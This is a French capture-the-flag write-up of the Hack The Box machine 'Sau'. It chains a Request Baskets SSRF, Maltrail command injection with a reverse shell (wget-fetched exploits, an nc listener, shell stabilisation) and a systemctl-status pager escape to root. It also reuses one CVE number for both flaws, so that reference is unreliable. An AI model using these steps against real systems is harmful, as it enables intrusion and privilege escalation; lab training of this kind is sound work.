---
layout: post
title: "Sau — Write-up (FR)"
date: 2026-12-09 12:00:00
description: "Retour d’expérience sur la machine Sau : SSRF via Request Baskets, exploitation de Maltrail et élévation de privilèges via systemd."
tags: [htb, writeup, linux, ssrf, privesc]
categories: [Write-ups]
writeup_id: htb-sau
writeup_platform: Hack The Box
writeup_title: Sau
writeup_language: fr
writeup_difficulty: Easy
writeup_image: assets/img/htb-sau-writeups/00-machine-card.png
giscus_comments: true
related_posts: false
---

Author : https://profile.hackthebox.com/profile/019c56c9-a8f8-721d-ad7b-fd7b3dd2f9de?utm_medium=copy_url

Machine_Url : https://app.hackthebox.com/machines/Sau

![Carte de la machine Sau](/assets/img/htb-sau-writeups/00-machine-card.png)

une fois qu'on a l'IP cible on peut lancer le scan nmap :

![Scan Nmap](/assets/img/htb-sau-writeups/01-nmap.png)

ce qu'on a :

- on est sur un hôte linux
- le port 22 qui fait tourner OpenSSH 8.2p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux ; protocole 2.0)
- le 55555 qui fait tourner un serveur HTTP golang
- le port 80 qui est filtré

le service cible à inspecter en premier pour moi c'est celui du port 55555 donc on y va :

le front end du serveur ressemble à ça

![Front end de Request Baskets](/assets/img/htb-sau-writeups/02-request-baskets.png)

le service qui tourne : request-baskets | Version: 1.2.1 donc on cherche des CVE potentielles qui touchent cette version :

j'ai trouvé cette CVE https://github.com/entr0pie/CVE-2023-27163

on lance nuclei pour confirmer :

![Scan nuclei](/assets/img/htb-sau-writeups/03-nuclei.png)

nuclei n'a rien trouvé mais essayons d'exploiter cette CVE manuellement, le POC est ici : https://github.com/entr0pie/CVE-2023-27163/blob/main/CVE-2023-27163.sh

la description de la CVE :

Request-baskets est une application web conçue pour collecter et enregistrer des requêtes sur une route spécifique, appelée basket. Lors de sa création, l'utilisateur peut spécifier un autre serveur vers lequel rediriger la requête. Le problème ici est que l'utilisateur peut spécifier des services non prévus, comme des applications fermées au réseau.

Par exemple : supposons que le serveur héberge Request-baskets (port 55555) et un serveur web Flask sur le port 8000. Le Flask est aussi configuré pour n'interagir qu'avec le localhost. En créant un basket qui redirige vers `http://localhost:8000`, l'attaquant peut accéder au serveur web Flask auparavant restreint.

on a remarqué avec le scan nmap que le port 80 était filtré, cet état peut être dû à une restriction de pare-feu ou quelque chose comme ça, donc essayons d'accéder au port 80 avec cette vuln :

```bash
wget https://raw.githubusercontent.com/entr0pie/CVE-2023-27163/main/CVE-2023-27163.sh
bash ./CVE-2023-27163.sh https://rbaskets.in/ http://attacker.com/
```

![Résultat de l'exploit SSRF](/assets/img/htb-sau-writeups/04-ssrf-poc.png)

sur l'url cible j'ai ceci :

![Page de login Maltrail exposée via SSRF](/assets/img/htb-sau-writeups/05-maltrail-login.png)

sur l'url cible on a un service qui tourne appelé Maltrail en version 0.53, je pense que c'est un SIEM ou quelque chose comme ça

des recherches sur la version cible révèlent cette CVE : CVE-2023-27163 qui est une vulnérabilité d'injection de commande non authentifiée, elle peut permettre l'exécution de commande à distance avec les privilèges du processus Maltrail sur l'hôte cible

le POC se trouve ici : https://github.com/spookier/Maltrail-v0.53-Exploit

## Explication de la vulnérabilité

Dans ce cas précis, le paramètre `username` de la page de login ne nettoie pas correctement l'entrée, permettant à un attaquant d'injecter des commandes OS

Le service utilise la fonction `subprocess.check_output()` pour exécuter une commande shell qui journalise le username fourni par l'utilisateur. Si un attaquant fournit un username spécialement forgé, il peut injecter des commandes shell arbitraires qui seront exécutées sur le serveur

En shell scripting, le point-virgule `;` est utilisé pour séparer plusieurs commandes. Donc, quand l'attaquant fournit un username qui inclut un point-virgule, suivi d'une commande shell, le shell traite tout ce qui suit le point-virgule comme une commande séparée. En gros, tout ce qui suit `;` s'exécutera quand même.

## Utilisation

Le script requiert trois arguments : l'adresse IP vers laquelle le reverse shell doit se connecter (IP d'écoute), le numéro de port sur lequel le reverse shell doit se connecter (port d'écoute) et l'URL du système cible

> Le script requiert que curl soit installé

```bash
python3 exploit.py [listening_IP] [listening_PORT] [target_URL]
```

Par exemple :

```bash
python3 exploit.py 1.2.3.4 1337 http://example.com
```

mais avant de lancer l'exploit on doit démarrer un listener sur la machine attaquante :

```bash
nc -lvnp 4444
```

une fois fait on peut lancer l'exploit :

![Exécution de l'exploit](/assets/img/htb-sau-writeups/06-exploit-run.png)

on a le shell

![Reverse shell reçu](/assets/img/htb-sau-writeups/07-reverse-shell.png)

maintenant stabilisons le shell qu'on a

avant on a besoin de savoir quelle version de python est sur le système cible avec

```bash
which python
which python2
which python3
```

![Vérification de python3](/assets/img/htb-sau-writeups/08-which-python.png)

on a python3 sur l'hôte donc la commande sera

```bash
python3 -c "import pty ; pty.spawn('/bin/bash')"
```

![Spawn d'un pty](/assets/img/htb-sau-writeups/09-pty-spawn.png)

on s'est connecté en tant qu'utilisateur puma sur le système cible

mais la stabilisation n'est pas encore terminée, maintenant on doit appuyer sur la touche `Ctrl + Z` et après ça lancer `stty raw -echo; fg`

![Shell stabilisé](/assets/img/htb-sau-writeups/10-stty-raw.png)

maintenant on a un shell stable

trouvons quel utilisateur a un accès shell à l'hôte

```bash
grep bash /etc/passwd
```

![Comptes avec un shell bash](/assets/img/htb-sau-writeups/11-passwd-bash.png)

il n'y a que l'utilisateur root et notre utilisateur actuel puma qui ont un accès shell sur l'hôte, maintenant élevons nos privilèges jusqu'à root :

pour ça on va investiguer le fichier sensible de tous les services qu'on a exploités

![Répertoire personnel de puma](/assets/img/htb-sau-writeups/12-home-puma.png)

pour maltrail j'ai trouvé :

- deux utilisateurs admin et local qui ont le même hash qui est changeme!

le compte root avec ce mot de passe ne fonctionne pas

![Configuration Maltrail](/assets/img/htb-sau-writeups/13-maltrail-conf.png)

![su root avec changeme échoue](/assets/img/htb-sau-writeups/14-su-root-fail.png)

vérifions les permissions locales

![Sortie de sudo -l](/assets/img/htb-sau-writeups/15-sudo-l.png)

notre utilisateur a la permission d'utiliser les privilèges root sans fournir de mot de passe sur la commande `/usr/bin/systemctl status` sur trail.service

trouvons le fichier cible et regardons nos permissions dessus

```bash
find / -name 'trail.service' -type f 2>/dev/null
```

on n'a aucune permission utile sur le fichier donc rien d'exploitable là (je comptais injecter quelque chose dedans si on avait un droit utile dessus)

mais j'ai trouvé que

## Vulnérabilité systemctl status

Une vulnérabilité de systemd dans les versions antérieures à la 247 pourrait permettre à un utilisateur local d'obtenir les privilèges root quand `systemctl status` était autorisé via certaines règles sudo. Le risque vient du pager `less` : dans certaines conditions, il pourrait lancer d'autres programmes avec les privilèges élevés de `systemctl`.

### Quand le problème peut survenir

- La machine fait tourner une version de systemd affectée, antérieure à la 247.
- Une configuration sudo permet à un utilisateur de lancer `systemctl status`.
- La sortie du status est assez longue pour s'ouvrir dans `less` ; le pager peut alors tourner avec les privilèges root.

![Version systemd vulnérable](/assets/img/htb-sau-writeups/16-systemd-version.png)

notre version de systemd (245) est vulnérable à ça, on a trouvé notre processus d'élévation de privilèges vers root

![Shell root obtenu](/assets/img/htb-sau-writeups/17-root-shell.png)

on est root !!!!!!!
